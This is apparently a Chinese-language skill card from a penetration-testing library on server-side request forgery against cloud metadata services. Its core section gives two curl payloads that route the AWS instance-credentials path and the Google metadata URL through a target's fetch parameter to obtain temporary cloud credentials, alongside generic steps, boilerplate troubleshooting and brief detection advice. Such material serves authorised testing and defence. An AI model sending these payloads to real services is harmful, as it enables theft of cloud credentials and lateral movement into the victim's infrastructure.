---
title: "SSRF：云元数据与凭证窃取"
severity: high
product: ""
versions: ""
ports: ""
keywords: "ssrf,云元数据与凭证窃取,next-gen,appsec,ssrf-cloud-detect,md,云元数据与凭证窃取｜web应用安全·发现阶段｜ssrf,——,发现与判定要点"
entry: "- 探测输出覆盖全部入口点，未发现处也记录『已检查』"
verified: false
sources: "HACKSEEK · next-gen/appsec/ssrf-cloud-detect.md"
---

# SSRF：云元数据与凭证窃取

> 域：Web应用安全 · 阶段：发现 · 难度：高阶
> 定位：SSRF：云元数据与凭证窃取 —— 发现与判定要点

## 目标与场景
元数据端点是云上 SSRF 的皇冠：拿到临时凭证即可横向进整套云资源。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
# 各云元数据端点探测
curl -s "http://target/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"
curl -s "http://target/fetch?url=http://metadata.google.internal/computeMetadata/v1/" -H 'Metadata-Flavor: Google'
```

## 验证方法
- 探测输出覆盖全部入口点，未发现处也记录『已检查』

## 常见失败与修正
- 编码/引号问题：Windows 命令注意单引号路径与 -gt/-eq 比较
- 网络受限：先探测出网与 DNS，再判断是否需要代理

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：ssrf-cloud
- 用 skill_search 检索：web
- 用 skill_search 检索：检测
